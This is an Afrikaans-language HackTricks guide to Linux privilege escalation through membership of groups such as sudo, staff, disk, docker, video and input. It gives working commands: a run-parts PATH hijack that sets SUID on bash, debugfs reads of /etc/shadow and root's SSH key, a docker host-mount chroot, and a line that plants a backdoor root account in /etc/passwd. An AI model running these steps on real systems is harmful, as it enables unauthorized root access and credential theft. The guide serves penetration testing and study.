# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Interessante groepe - Linux-privesc

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo-/admin-groepe

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Metode 1**

**Soms** bevat ’n stelsel se **/etc/sudoers** -beleid (of ’n lêer wat daarby ingesluit is) inskrywings soos:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Dit beteken dat enige gebruiker wat deur een van die inskrywings ooreenstem, enige opdrag as enige teikengebruiker deur `sudo` kan uitvoer (onderhewig aan die res van die beleid).<sup>[[3]](#references)</sup>

As dit die geval is, kan jy **root word deur eenvoudig** die volgende uit te voer:

```
sudo su
```

As `sudo -l` ’n beperkte `adduser`-aanroep met slegs ’n gebruikersnaam toelaat, kyk of dit ’n primêre groep met dieselfde naam skep wat nog nie bestaan nie. ’n Nuwe rekening in daardie groep kan voorregte verkry as die effektiewe sudoers-beleid dit reeds aan `%group` toestaan; bevestig sowel die groep-skeppingsgedrag as die groepreël voordat jy dit as ’n voorregverhogingsroete beskou. Die skep van ’n rekening verander die stelsel, dus moet jy eers die beleid nagaan.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Metode 2

Vind alle SUID-binêre lêers en kyk of die **Pkexec**-binêre lêer daar is:

```bash
find / -perm -4000 2>/dev/null
```

As **pkexec ’n SUID-binêre lêer is**, kan dit ’n program as ’n ander gebruiker uitvoer slegs wanneer polkit die aangevraagde handeling magtig; die SUID-bis alleen waarborg nie root nie. Gaan die geïnstalleerde beleid en die teikensessie se magtiging na, eerder as om aan te neem dat lidmaatskap van **sudo** of **admin** voldoende is.<sup>[[4]](#references)[[5]](#references)</sup>

Vir die afsonderlike [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt)-roete, bevestig eers dat `pkexec` ’n uitvoerbare **root-besitte SUID** -lêer is. ’n Geïnstalleerde binêre lêer sonder daardie bis is nie die plaaslike SUID-voorregverhoging wat in die advies beskryf word nie. ’n Weergawe-string van die stroomopbron is slegs ’n leidraad: verspreidings kan die regstelling [na ouer pakketweergawes terugvoer](https://ubuntu.com/security/CVE-2021-4034), dus moet jy die geïnstalleerde verskafferpakket en versagtings nagaan voordat jy dit kwesbaar noem.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) is ’n ander polkit-roete: ’n D-Bus-magtigingswedloop, nie ’n SUID-fout in `pkexec` nie. Gaan die geïnstalleerde verskaffer se polkit-pakket na, asook of ’n bereikbare bevoorregte D-Bus-handeling ’n nuttige verandering kan aanbring; ’n rekening-skeppingsroete vereis ook ’n geskikte diens soos AccountsService, en enige nuwe groep se sudo-toegang hang af van die effektiewe sudo-beleid. ’n Gerapporteerde polkit-weergawe of geïnstalleerde diens is op sigself slegs ’n moontlike kandidaat, veral waar verskaffers regstellings [terugvoer](https://access.redhat.com/security/cve/cve-2021-3560). Passiewe verkenning behoort nie die wedloop te aktiveer nie.

Op verspreidings wat steeds die ouer Local Authority-agterkant gebruik, kan jy die groepreëls daarvan met die volgende nagaan:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Die relevante groepname en verstekwaardes verskil per verspreiding; ’n groep is hier slegs nuttig as die plaaslike beleid dit noem.<sup>[[5]](#references)</sup>

Om **root te word, kan jy die volgende uitvoer**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

As jy **pkexec** probeer uitvoer en hierdie **fout** kry:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

In ’n SSH-sessie sonder ’n geregistreerde verifikasie-agent kan `pkexec` met hierdie fout misluk, selfs wanneer die beleid andersins die handeling sou toelaat; polkit dokumenteer `pkttyagent` as ’n teksverifikasie-agent vir nie-rekenaarsessies. Die presiese gedrag hang van die weergawe en verspreiding af, so verifieer die plaaslike beleid en agentopstelling. Een ompad wat vir geraakte NixOS-weergawes gerapporteer is, gebruik **2 verskillende SSH-sessies**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

’n ACL wat een rekening toegang tot `su` weier, is op daardie uitvoerbare lêer van toepassing, nie op elke roete na ’n handeling wat deur ’n administrateur gemagtig is nie. As ’n administrateur se aanmeldbewys onafhanklik blootgelê is, gaan na of ’n afsonderlike handeling, soos om ’n tydelike stelseldiens met `systemd-run` te begin, deur die effektiewe polkit-beleid toegelaat word, watter identiteit die verifikasiemiddelaar aanvaar, en watter identiteit die gevolglike diens sou gebruik. [Polkit onderskei tussen verifikasie as die sessie-eienaar en as ’n administrateur](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), terwyl [systemd-run ’n tydelike diens by die stelselbestuurder kan aanvra](https://systemd.io/CONTROL_GROUP_INTERFACE/). ’n Geskiedenisinskrywing, geïnstalleerde opdrag of leesbare beleidslêer alleen bewys nie dat magtiging verleen is of dat aanmeldbewyse geldig is nie; ’n passiewe ondersoek behoort nie aanmeldbewyse in te dien of ’n eenheid te begin nie.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheel-groep

Soms kan ’n sudoers-beleid ook hierdie inskrywing bevat:

```
%wheel	ALL=(ALL:ALL) ALL
```

Dit beteken dat enige gebruiker wat deur die inskrywing ooreenstem, enige opdrag as enige teikengebruiker deur `sudo` kan uitvoer (onderhewig aan die res van die beleid).<sup>[[3]](#references)</sup>

As dit die geval is, kan jy **root word deur bloot die volgende uit te voer**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadow-groep

Op stelsels waar die toestemmings dit toelaat, kan gebruikers in die **shadow** -groep **/etc/shadow** **lees**; verifieer die werklike modus en ACL’s op die teiken:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Lees dus die lêer en probeer om **’n paar hashes te kraak**.

Kort nuanse oor sluitstatus wanneer hashes getriageer word:
- Inskrywings met `!` of `*` is oor die algemeen nie-interaktief vir wagwoordaanmeldings nie.
- `!hash` beteken dat die wagwoord gesluit is; die oorblywende karakters stel die wagwoordveld voor soos dit was voordat dit gesluit is.
- ’n Veld wat `*` bevat, is nie ’n geldige `crypt(3)`-hash nie en verhoed aanmelding met ’n UNIX-wagwoord; moenie daaruit aflei of ’n wagwoord voorheen ingestel is nie.
Dit is nuttig om rekeninge te klassifiseer, selfs wanneer direkte aanmelding geblokkeer word.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staff-groep

**staff**: Laat gebruikers toe om plaaslike wysigings aan die stelsel (`/usr/local`) aan te bring sonder wortelvoorregte (let daarop dat uitvoerbare lêers in `/usr/local/bin` in die PATH-veranderlike van enige gebruiker is, en uitvoerbare lêers met dieselfde naam in `/bin` en `/usr/bin` kan “oorskryf”). Vergelyk dit met die groep “adm”, wat meer met monitering/sekuriteit verband hou.<sup>[[2]](#references)[[7]](#references)</sup>

Op Debian-konfigurasies waar `/usr/local/bin` in `PATH` voor `/usr/bin` kom (soos in die voorbeelde hieronder), word ’n opdrag sonder ’n volledige pad eerste na die kopie in `/usr/local/bin` opgelos; bevestig die effektiewe `PATH` op die teiken.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

As ’n bevoorregte proses ’n opdrag sonder ’n volledige pad via ’n skryfbare `/usr/local/bin` vind, kan die vervanging van daardie opdrag met die proses se voorregte uitgevoer word; bevestig die werklike pad en sneller voordat jy toets.

Op Ubuntu-stelsels voer `pam_motd` tydens aanmelding uitvoerbare skrifte via `run-parts --lsbsysinit` as root uit; cron-take kan ook `run-parts` gebruik, maar dit hang van die verspreiding en konfigurasie af.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

By ’n nuwe SSH-aanmelding kan `pspy` help bevestig of hierdie pad werklik op die teiken aangeroep word; dit kan prosesopdragreëls waarneem sonder worteltoegang.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Ontgin**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Skyfgroep

Lidmaatskap van die **disk** -groep kan rou toegang tot bloktoestelle verleen en is dikwels **naby aan worteltoegang**; Debian beskryf dit as grootliks gelykstaande aan worteltoegang, maar verifieer die werklike toesteltoestemmings en berginguitleg op die teiken.<sup>[[7]](#references)</sup>

Algemene toestelpaadjies sluit `/dev/sd*` in, maar NVMe- en ander berginguitlegte gebruik ander name.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` werk met ext2/ext3/ext4-lêerstelsels; paadjies soos `/root` en `/etc/shadow` hierbo is lêers binne die oopgemaakte lêerstelsel, terwyl die tweede argument vir `dump` ’n uitvoerpad op die oorspronklike lêerstelsel is.<sup>[[8]](#references)</sup> Byvoorbeeld, dit onttrek `/tmp/asd1.txt` uit die oopgemaakte lêerstelsel na `/tmp/asd2.txt` op die oorspronklike lêerstelsel:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Die `-w`-opsie maak die lêerstelsel leesbaar en skryfbaar oop, en die `write`-opdrag kopieer ’n oorspronklike lêer na die oopgemaakte lêerstelsel. Vermy dit op ’n gemonteerde, aktiewe lêerstelsel, aangesien direkte wysigings die lêerstelsel kan beskadig; werk waar moontlik vanaf ’n vanlyn beeld.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Videogroep

Met die opdrag `w` kan jy **vind wie by die stelsel aangemeld is** , en dit sal ’n uitvoer soos die volgende een wys.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Die **tty1** -inskrywing dui op die eerste virtuele Linux-konsole; dit bewys op sigself nie dat ’n gebruiker fisies by die masjien teenwoordig is nie, veral nie in houers of ander omgewings nie.<sup>[[21]](#references)</sup>

Op stelsels wat ’n leesbare raambuffertoestel beskikbaar stel, kan lidmaatskap van die **video** -groep toegang tot daardie toestel verleen. Die Linux-raambufferkoppelvlak dokumenteer `/dev/fb0` as ’n leesbare geheuetoestel waarvan ’n kopie vir ’n skermskoot gemaak kan word; die pad `/sys/class/graphics/fb0/virtual_size` is slegs beskikbaar waar daardie fbdev-sysfs-kenmerk bestaan, kyk dus eers op die teiken.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

As die geïnstalleerde weergawe van **GIMP** ’n invoerder vir rou data bied, maak **`screen.raw`** met daardie invoerder oop; ondersteuning en kontroles verskil na gelang van die weergawe en inprop.<sup>[[22]](#references)</sup>

![Skyfgroep - Videogroep: Om die rou beeld oop te maak, kan jy GIMP gebruik; kies die screen.raw-lêer en kies Raw image data as lêertipe](<../../../images/image (463).png>)

Stel die beeld se breedte en hoogte in sodat dit by die raambuffergeometrie pas; probeer die beskikbare pixel-formate/beeldtipes totdat die uitvoer leesbaar is.<sup>[[9]](#references)</sup>

![Skyfgroep - Videogroep: Verander dan die breedte en hoogte na dié wat op die skerm gebruik word en probeer verskillende beeldtipes (en kies die een wat die skerm die duidelikste wys)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Invoergroep

Op stelsels waar die `input`-groep leestoegang tot sleutelbordgebeurtenistoestelle kry, kan ’n lid rou sleuteldrukke vanaf daardie toestel waarneem. Kontroleer eers die werklike modus en ACL: ’n aktiewe plaaslike sessie kan eerder toegang via ’n `uaccess`-ACL kry, en die groepnaam alleen waarborg nie toegang nie.<sup>[[23]](#references)[[24]](#references)</sup>

Vind die sleutelbord se `eventX`-hanteerder, bevestig dat die huidige rekening die nodus kan lees en monitor dan ’n kort, gemagtigde toets met `evtest`. **Moenie** `--grab` gebruik nie: dit neem eksklusiewe toegang en kan keer dat ander toepassings invoer ontvang.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` rapporteer sleutelkodes, nie klaargemaakte teks nie: waarde `1` beteken druk, `0` beteken loslaat en `2` beteken herhaling. Dit kan sleutels openbaar wat in ’n ander sessie met daardie fisiese sleutelbord getik word, insluitend wagwoorde, maar verleen nie op sigself worteltoegang nie. ’n Werkskermsaamsteller maak nie toegang tot die rou toestelknoop ongedaan nie.<sup>[[25]](#references)</sup>

Vir die breër identiteits- en sessiekontroles, sien [gebruikers en sessies](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Root-groep

Lidmaatskap van die **root** -groep gee nie jou root se UID nie, maar groep-skryfbare lêers wat deur `root` besit word, kan steeds interessant wees wanneer bevoorregte dienste of biblioteke dit gebruik. Verifieer die lêer se werklike toestemmings en hoe dit gebruik word voordat jy dit as ’n pad na voorregte-eskalasie beskou.

**Kyk watter lêers root-groeplede kan wysig**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Docker-groep

Lidmaatskap van die `docker`-groep verleen toegang op root-vlak tot die Docker-daemoon op standaard rootful-installasies. Omdat bind-monterings by verstek lees-en-skryf is, kan ’n gebruiker wat daardie daemoon beheer die gasheer se `/` in ’n houer monteer en gasheerlêers verander; dit gee die gebruiker in wese root-toegang op die gasheer.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Groep-lidmaatskap kan buite sinkronisasie wees tussen `/etc/group`, `/etc/gshadow` en die huidige proses-token. As ’n gebruiker nie in `id -nG` verskyn nie, maar `newgrp docker` slaag, kontroleer die groep wat `id` in die nuwe dop wys en toets of die Docker-sokkel werklik skryfbaar is en ’n rootful-daemoon bedien. Die groepnaam alleen bewys nie beheer oor die gasheer nie. Beperk enige geoutomatiseerde `newgrp`-toets sodat ’n wagwoordaanvraag nie die enumerasie kan laat vassteek nie.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Ten slotte, as jy nie van enige van die vorige voorstelle hou nie, of hulle om een of ander rede nie werk nie (Docker-API-firewall?), kan jy altyd probeer om **’n bevoorregte houer te laat loop en daaruit te ontsnap** , soos hier verduidelik:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

As jy skryftoestemmings op die Docker-sokkel het, lees [**hierdie plasing oor hoe om voorregte te eskaleer deur die Docker-sokkel te misbruik**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxd-groep

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>adm-groep

Gewoonlik het **lede** van die **`adm`** -groep toestemmings om **loglêers te lees** wat in _/var/log/_ geleë is.\
As jy dus ’n gebruiker in hierdie groep gekompromitteer het, moet jy beslis **na die logs kyk**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>backup- / operator- / lp- / mail-groepe

Hierdie groepe het betekenisse wat van die diens en verspreiding afhang. Debian dokumenteer `backup` vir gedelegeerde rugsteun/herstel, `lp` vir drukkerdaemone en `mail` vir `/var/mail`; kontroleer dus plaaslike toestemmings voordat jy lidmaatskap as ’n pad na voorregte beskou.<sup>[[7]](#references)</sup>

Dit is dikwels **roetes vir die ontdekking van aanmeldbewyse** eerder as direkte roetes na root:
- **backup**: kan argiewe met konfigurasies, sleutels, databasisstortings of tokens blootstel.
- **operator**: platformspesifieke bedryfstoegang wat sensitiewe looptyddata kan uitlek.
- **lp**: druktoue/-spoolgidse kan dokumentinhoud bevat.
- **mail**: e-posspoolgidse kan skakels vir wagwoordterugstelling, OTP’s en interne aanmeldbewyse blootstel.

Beskou lidmaatskap hier as ’n bevinding van blootstelling aan data met ’n hoë waarde, en ondersoek hergebruik van wagwoorde/-tokens.

## <span class="translation-source-anchor" id="auth-group"></span>Auth-groep

Op OpenBSD, wanneer S/Key opgestel is, word `/etc/skey` deur `root:auth` besit, en toegang tot die rekords daarvan vereis die groep `auth`; YubiKey-rekords word in `/var/db/yubikey` gestoor.<sup>[[16]](#references)[[17]](#references)</sup> ’n Kwesbare OpenBSD 6.6-opstelling met S/Key of YubiKey geaktiveer het plaaslike gebruikers met `auth`-voorregte toegelaat om root te word; Qualys dokumenteer die voorvereiste en uitbuitingsketting, en die gekoppelde PoC implementeer dit.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [pkexec/pkttyagent-verifikasie sonder ’n GUI-sessie (NixOS-kwessie #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [Stelselgroepe - Debian-wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian-manualbladsye](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — polkit-verwysingshandleiding](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — polkit-verwysingshandleiding](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Linux-manbladsy](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian-sekuriteitshandleiding](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Linux-manbladsy](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Die raambuffertoestel — Linux-kerneldokumentasie](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu-manbladsye](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian-manbladsye](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — onvoorregte Linux-prosesmonitering](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Bestuur Docker as ’n gebruiker sonder root-voorregte](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Laat houers loop — Docker-dokumentasie](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD-manbladsye](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD-manbladsye](https://man.openbsd.org/login_yubikey.8)
- [18] [Verifikasiekwesbaarhede in OpenBSD — Qualys-sekuriteitsadvies](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — plaaslike uitbuitings-PoC](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Linux-manbladsy](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux-toesteltoewysings (4.x+-weergawe)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Beeldinvoer en -uitvoer — GIMP-dokumentasie](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Riglyne vir toestemming op beep-toestelle — Debian-bronne](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd-handleiding](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Invoergebeurteniskodes — Linux-kerndokumentasie](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian-manbladsye](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
